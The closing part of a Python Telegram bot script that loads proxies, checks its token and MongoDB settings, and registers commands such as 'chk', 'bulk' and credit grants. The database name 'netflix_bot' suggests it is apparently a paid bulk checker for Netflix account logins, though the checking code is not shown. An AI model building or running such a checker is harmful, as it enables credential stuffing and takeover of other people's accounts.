            for line in fh:
                proxy = line.strip()
                if proxy and not proxy.startswith("#"):
                    VALID_PROXIES.append(proxy)
    if VALID_PROXIES:
        print("[*] Proxies: {}".format(len(VALID_PROXIES)))
    else:
        print("[*] Running without proxies")

    print("[+] Bot starting...")
    env_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
    if _ENV_LOADED:
        print("[*] Loaded .env from {}".format(env_path))
    else:
        print("[*] No .env at {} (using process env only)".format(env_path))
    if not BOT_TOKEN:
        print("[!] BOT_TOKEN missing")
        print("    Create .env next to bot.py with:")
        print("    BOT_TOKEN=123456:ABC...")
        print("    ADMIN_IDS=1319274974,5654731038")
        print("    MONGO_URI=mongodb+srv://...")
        print("    MONGO_DB=netflix_bot")
        print("    Or in this PowerShell:")
        print('    $env:BOT_TOKEN="123456:ABC..."')
        return
    if ":" not in BOT_TOKEN:
        print("[!] BOT_TOKEN format bad (need id:secret). length={}".format(len(BOT_TOKEN)))
        return
    print("[*] Token ok (id={})".format(BOT_TOKEN.split(":", 1)[0]))
    if not ADMIN_IDS:
        print("[!] ADMIN_IDS empty -- no admin commands")
    else:
        print("[*] Admins: {}".format(ADMIN_IDS))
    if not MONGO_URI:
        print("[!] MONGO_URI not set -- credits will fail until set")
    else:
        print("[*] MONGO_URI set (db={})".format(MONGO_DB))
        try:
            _credits_col()
            _users_col()
            _activity_col()
            print("[+] Mongo ready db={} collections=users,credits,activity".format(MONGO_DB))
        except Exception as exc:
            print("[!] Mongo connect failed: {}".format(exc))
    try:
        updater = Updater(BOT_TOKEN, use_context=True)
    except Exception as exc:
        print("[!] Updater failed: {}".format(exc))
        return
    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("chk", cmd_chk))
    dp.add_handler(CommandHandler("bulk", cmd_bulk))
    dp.add_handler(CommandHandler("status", status))
    dp.add_handler(CommandHandler("cancel", cmd_cancel))
    dp.add_handler(CommandHandler("credits", cmd_credits))
    dp.add_handler(CommandHandler("grant", cmd_grant))
    dp.add_handler(CommandHandler("setcredits", cmd_setcredits))
    dp.add_handler(CommandHandler("bulks", cmd_live_bulks))
    dp.add_handler(CommandHandler("livebulks", cmd_live_bulks))
    dp.add_handler(CommandHandler("forcecancel", cmd_forcecancel))
    dp.add_handler(CommandHandler("cancelall", cmd_cancel_all))
    dp.add_handler(CommandHandler("cancelq", cmd_cancel_queue))
    dp.add_handler(CallbackQueryHandler(on_bulk_callback, pattern=r"^bulk:"))
    dp.add_handler(MessageHandler(Filters.document, handle_document))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_text))

    def _error_handler(update, context):
        err = context.error
        if isinstance(err, RetryAfter):
            wait = getattr(err, "retry_after", 0)
            print("[!] dispatcher RetryAfter: sleep up to {:.0f}s".format(min(float(wait or 0), _MAX_FLOOD_SLEEP)))
            _sleep_retry_after(err, "dispatcher")
            return
        if isinstance(err, (NetworkError, TimedOut)):
            print("[!] dispatcher network: {}".format(err))
            return
        print("[!] dispatcher error: {!r}".format(err))

    dp.add_error_handler(_error_handler)
    updater.start_polling()
    updater.idle()


if __name__ == "__main__":
    main()
